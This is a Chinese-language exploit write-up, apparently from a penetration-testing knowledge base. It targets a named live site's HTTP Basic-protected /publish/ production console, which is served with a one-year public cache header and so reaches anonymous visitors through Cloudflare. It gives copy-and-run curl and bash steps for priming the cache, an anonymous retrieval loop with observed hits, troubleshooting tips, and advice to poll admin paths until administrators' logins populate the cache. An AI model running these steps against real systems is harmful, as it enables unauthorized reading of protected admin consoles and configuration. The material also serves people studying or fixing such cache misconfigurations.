# ReloadHero /publish/ 管理页被标为可公开缓存 1 年 + Cloudflare 边缘缓存 → 匿名读取受 Basic 保护的生产发布控制台

> 本文实测目标：`www.reloadhero.com`（下文 `HOST`）。同类目标把 `HOST` 换掉即可，判据与步骤完全通用。
> 本条针对的是 **HTML 页面文档 `/publish/`**，不是 `/_next/data/*.json` 数据路由（两者机制与入口不同，见第 5 节）。

## 0. 一句话结论

`/publish/` 是 HTTP Basic（`WWW-Authenticate: Basic realm="ReloadHero publish"`）保护的**生产发布控制台页面**。通过鉴权后返回的 200 **HTML 文档**带：

```
cache-control: max-age=31536000, must-revalidate
```

—— **没有 `private`、没有 `no-store`**，等于源站主动声明「这页可以公开缓存 1 年」。前置 Cloudflare 按 `scheme+host+path+query` 缓存且缓存键不含 `Authorization`，于是：

1. 任意一个**带唯一 query 的 URL**（例：`/publish/?prime=1794401524`）被一次**合法 Basic 请求**回源（真实管理员登录，或攻击者用自己的 Basic 预热）；
2. 之后**完全不带 `Authorization`、不带 Cookie** 的匿名请求，只要落在同一 URL 上，就会拿到 `cf-cache-status: HIT` 的 **200 受保护页面**，正文含 `"authorised":true` 和生产 `stage` 配置。

定性：**认证响应被当作公共资源缓存的页面级鉴权绕过**（cache/authz control failure）。不需要投毒，纯读。

与 cache deception 的区别：不是把受害者骗去访问攻击者构造的静态化 URL，而是**源站自己把受保护页面标成可公开缓存**；唯一 query 只是用来制造一个干净、可稳定命中的缓存键。

## 1. 前置条件

| # | 条件 | 怎么确认 |
|---|---|---|
| 1 | `/publish/`（或同类管理页）由 HTTP Basic 保护 | 匿名 GET 返回 `401` + `www-authenticate: Basic realm="..."` |
| 2 | 通过鉴权后的 200 **文档响应**带长 `max-age` 且无 `private`/`no-store` | 拿任意 Basic 打一次，看 `cache-control` |
| 3 | 前置 Cloudflare（或其他按 URL 缓存的 CDN） | 响应头有 `cf-ray` / `cf-cache-status` / `server: cloudflare` |
| 4 | 缓存条目已被填充过该 URL | 真实管理员浏览过同一 URL（带同一 query），或自己拿 Basic 预热一次 |
| 5 | 请求落到已填充的边缘节点 | `cf-cache-status: HIT` 且 `age>0`；冷节点仍回源 401 |

第 4 条里的 Basic 凭据来源不在本条复写：同靶条目 `reloadhero-publish-console-hardcoded-basic-rlh`（id=1303）记录了从 `/publish/` 的公开前端 chunk 明文捞 Basic 的做法。**没有凭据也能打**——只要真实管理员登录过一次（任何一次页面访问都会被动预热该 URL 的缓存），或者历史缓存条目仍在（本靶 `max-age` 是一年）。

## 2. 复现步骤（照抄可跑）

```bash
HOST=www.reloadhero.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 本机有系统代理时必须绕开/固定出口，否则边缘节点漂移会稀释命中率
CURL="curl -sk --noproxy '*' -A $UA"
PRIME=$(date +%s)          # 唯一 query，每次流程换一个，避免撞到别人的缓存条目
```

### 2.1 基线（必须先做，否则后面的 200 无法归因）

```bash
$CURL -D - -o /dev/null "$https://$HOST/publish/?prime=notyet-$PRIME"
```

期望（阴性）：

```
HTTP/2 401
cache-control: no-store, no-cache, must-revalidate
cf-cache-status: MISS        # 或 DYNAMIC
www-authenticate: Basic realm="ReloadHero publish"
```

> 关键：**401 分支带 `no-store`**，永远不会入缓存；只有 200 分支才是「可公开缓存」的那条。这一点把「鉴权失效」排除掉了。

### 2.2 预热（填充缓存条目）

```bash
$CURL -D - -H "Authorization: Basic <REDACTED_BASIC>" \
  -o prime_body.html "https://$HOST/publish/?prime=$PRIME"
```

期望：

```
HTTP/2 200
cache-control: max-age=31536000, must-revalidate
cf-cache-status: MISS          # 这一次回源，同时把条目写进边缘缓存
content-type: text/html; charset=utf-8
```

```bash
grep -o '"authorised":[a-z]*' prime_body.html
grep -o '"stage":{"key":"[^"]*"' prime_body.html
# 期望：authorised:true / stage key=production
```

### 2.3 匿名命中（核心 PoC）

```bash
for i in $(seq 1 15); do
  code=$($CURL -o anon_body.html -w '%{http_code}' -D hdr_$i.txt \
        "https://$HOST/publish/?prime=$PRIME")
  echo "try$i code=$code $(grep -i '^cf-cache-status' hdr_$i.txt | tr -d '\r') \
$(grep -i '^age:' hdr_$i.txt | tr -d '\r') $(grep -i '^cf-ray' hdr_$i.txt | tr -d '\r')"
  [ "$code" = 200 ] && cp anon_body.html anon_hit_$i.html
  sleep 1
done
```

请求里**没有任何 `Authorization` / `Cookie`**。命中回显：

```
try3  code=200 cf-cache-status: HIT  age: 19  cf-ray: <ray>-GRU   size=9694
try4  code=200 cf-cache-status: HIT  cf-ray: <ray>-UDI
try8  code=200 cf-cache-status: HIT  cf-ray: <ray>-SJK
try12 code=200 cf-cache-status: HIT  age: 51  cf-ray: <ray>-GRU
try14 code=200 cf-cache-status: HIT  age: 56  cf-ray: <ray>-GIG
try15 code=200 cf-cache-status: HIT  age: 59  cf-ray: <ray>-GIG
其余 9 次：HTTP/2 401 + cache-control: no-store
```

本靶实测命中率 **6/15**，命中与否只取决于请求落到哪个边缘 colo（已填充的节点 HIT，冷节点回源 401）。

```bash
# 确认匿名拿到的就是 2.2 里带凭据渲染的同一份页面
grep -o '"authorised":[a-z]*' anon_hit_3.html
grep -o '"stage":{"key":"[^"]*"' anon_hit_3.html
```

### 2.4 阴性控制（同做，防误判）

换一个**从未被任何人访问过**的唯一 query，匿名打：

```bash
$CURL -D - -o ctl.html "https://$HOST/publish/?prime=never-$RANDOM$RANDOM"
```

期望：

```
HTTP/2 401
cache-control: no-store, no-cache, must-revalidate
cf-cache-status: MISS
{"authorised":false}
```

→ 同一个 `/publish/` 路径，未预热的 URL 稳定 401；已预热的 URL 匿名即 200 HIT。差异只在 URL 的 query 值，坐实是**缓存条目**而非服务端放行。

## 3. 判据（四条同时成立才定性）

| # | 观测 | 含义 |
|---|---|---|
| 1 | 未预热 URL → 401 + `cache-control: no-store` + `cf-cache-status: MISS` | 上游确实做鉴权；鉴权本身没坏 |
| 2 | 带合法 Basic 的 200 → `cache-control: max-age=31536000, must-revalidate`（无 private/no-store）+ `MISS` | 源站把**认证后的页面文档**声明为可公开缓存 → 根因在应用侧响应头 |
| 3 | 同一 URL 无 Authorization/Cookie → 200 + `cf-cache-status: HIT` + `age>0`，body 与 ② 同（含 `"authorised":true`） | 匿名从边缘缓存取到受保护页面 |
| 4 | 另一个未预热唯一 query 匿名 → 401 + MISS | 排除「目标本来就公开」，差异只在缓存键 |

只有 ①②③ 时记为「疑似缓存泄露」；补 ④ 才能锁死为缓存机制。

> 可选加固证据（有第二个 Basic 值时最好加上）：用**错误** Basic（`-u wrong:wrong`）打同一已预热 URL，仍 200 + HIT + 与匿名同 body/etag → 缓存键不含 Authorization，不是服务端放行。

## 4. 机制

- 应用侧：`/publish/` 的 200 分支统一带 `cache-control: max-age=31536000, must-revalidate`，401 分支带 `no-store`。前者是 Vercel 默认/页面级配置漏掉了 `private`，等于对全世界 CDN 说「可以存一年」。
- CDN 侧：Cloudflare 默认键 = `scheme + host + path + query`，**不含 `Authorization`/`Cookie`**。对普通静态规则下带 Authorization 的请求 CF 会绕过缓存，但如果站点对该路径开了 Cache Everything / Edge Cache TTL，或者响应本身带长 `max-age` 且被视为可缓存资源，缓存行为由规则/响应头决定，鉴权头不参与键。
- 结果：一份**认证态 HTML**（管理控制台首屏，含 `authorised:true`、stage 配置、发布表单参数）变成公共资源。真实管理员每访问一次某个 URL，就把那条 URL 的缓存喂给所有人，最长一年。

## 5. 与同靶 `/_next/data` 条目的差异（别混用）

| | 本条（id=本条） | `reloadhero-next.js-_next-data-…`（id=1308） |
|---|---|---|
| 入口 | **HTML 文档** `GET /publish/?prime=<ts>` | **数据路由** `GET /_next/data/{buildId}/api/publish/status.json?` |
| 可缓存的原因 | 源站 200 自身带 `max-age=31536000`（应用侧缓存头错误） | 源站 200 不带 `no-store` + CF 对 `/_next/data/*` 开了 Cache Everything |
| query 要求 | **任意唯一值**都能成为一个可缓存键（`?prime=123`、`?_=<rand>` 均可） | 实测只有**末尾空 query `?`** 命中，`?a=1`/`?_=1` 均 401 MISS |
| 泄露内容 | 整个控制台页面 DOM/内联 `__NEXT_DATA__`、`"authorised":true`、`stage.key=production`、hosts | deployment id / Vercel URL / inspectorUrl / publish SSR pageProps |
| 需要 buildId | 不需要 | 需要（从公开页 `__NEXT_DATA__` 取） |

两条可以同时打、互为佐证，但**报告时分开写**：根因一个是应用响应头，一个是 CF 路径规则。

## 6. 失败时的常见原因（按排查顺序）

1. **落到冷边缘节点**：`cf-cache-status: MISS` + 401。看 `cf-ray` 后缀地区码，换出口/多打 10~20 次；命中率与节点分布强相关（本靶 6/15）。
2. **自己带了缓存抑制头**：`Cache-Control: no-cache`、`Pragma: no-cache`、`max-age=0` 会强制回源，必然 MISS。删掉。
3. **URL 不完全一致**：协议(http/https)、host 大小写、末尾斜杠 `/publish` vs `/publish/`、query 顺序、多余 `#fragment` 都是不同缓存键。必须字符串级复刻预热时的那一条。
4. **预热没成功**：预热请求本身若返回 401（凭据错/被 WAF 拦/被 CF Access 拦），不会写入任何条目；先确认 2.2 是 200 且 `MISS`。
5. **条目已过期或被 purge**：`age` 接近 `max-age` 或发布流水线触发 purge，重新预热一次。
6. **方法/编码不一致**：HEAD、HTTP/1.1、改 `Accept-Encoding` 可能落到不同缓存条目或不同规则，实测这些多为 MISS；用 GET + 默认头。
7. **401 页也带 `no-store`，别拿它当命中**：只有 200 才证明绕过。

## 7. 利用上限与扩展

- 能拿到：缓存那一刻的**完整管理页 HTML**（含内联 `__NEXT_DATA__` 里的 stage/hosts/表单字段/功能开关），足以做后台功能测绘、拿发布链参数、定位其它管理接口。
- 不能：读取缓存之后的新数据（条目冻结）；也不能主动把攻击者的响应写进缓存（这需要先有 200 的凭据响应，等于已经有权限）。
- 通用化：任何 **Basic/Authorization 保护的 HTML 管理页 + 前置 CDN** 都可能中招。判据只要三步：匿名 401 是否带 `no-store`、带凭据 200 是否带长 `max-age` 且无 `private`、唯一 query 预热后匿名是否 HIT。
- 顺带注意：真实管理员登录 = 被动预热。所以即使没有凭据，也可以**持续轮询常见管理路径 + 唯一/常见 query**，等管理员上班把缓存喂出来（`age` 小、`HIT` 即命中）。

## 8. 关联条目

- `reloadhero-publish-console-hardcoded-basic-rlh`（id=1303）：`/publish/` Basic 凭据来源（公开前端 chunk 明文）；本条 2.2 的预热凭据由此获得，正文不复写。
- `reloadhero-next.js-_next-data-路由-cloudflare-缓存键不含-authoriza`（id=1308）：同靶 `/_next/data` 数据路由的缓存键缺陷，泄露 deployment/inspectorUrl。
- `next.js-_next-data-路由-cloudflare-边缘缓存忽略-authorization-导致受保护`（id=1309）：该类缺陷的通用判据与利用上限（数据路由版）。